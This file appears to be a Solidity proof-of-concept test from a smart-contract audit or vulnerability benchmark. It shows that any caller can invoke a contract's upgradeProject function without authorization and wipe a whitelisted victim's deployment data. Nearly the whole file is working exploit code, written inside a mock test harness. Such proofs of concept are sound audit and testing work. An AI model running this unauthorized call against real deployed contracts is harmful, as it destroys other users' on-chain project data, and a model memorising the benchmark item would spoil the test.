// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_146_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Setup: NFT contract, whitelist victim, mint NFT
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        address victim = address(0xBEEF);
        uint256 tokenId = 1;
        nft.mint(victim, tokenId);
        blueprint.addWhitelistAddress(victim);

        // Victim creates a project via the whitelist path
        bytes32 pid = bytes32(uint256(0x1234));
        string memory base64Proposal = "proposal";
        string memory serverURL = "https://example.com";
        vm.prank(victim);
        blueprint.createAgentWithWhitelistUsers(pid, base64Proposal, address(0), serverURL, tokenId);

        // Before: project has deployment data
        (, , bytes32[] memory deploymentsBefore) = blueprint.getProjectInfo(pid);
        assertGt(deploymentsBefore.length, 0, "no deployment before");

        // Attacker calls upgradeProject without authorization
        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // After: deployment data is cleared
        (, , bytes32[] memory deploymentsAfter) = blueprint.getProjectInfo(pid);
        assertEq(deploymentsAfter.length, 0, "deployments not cleared");
    }
}
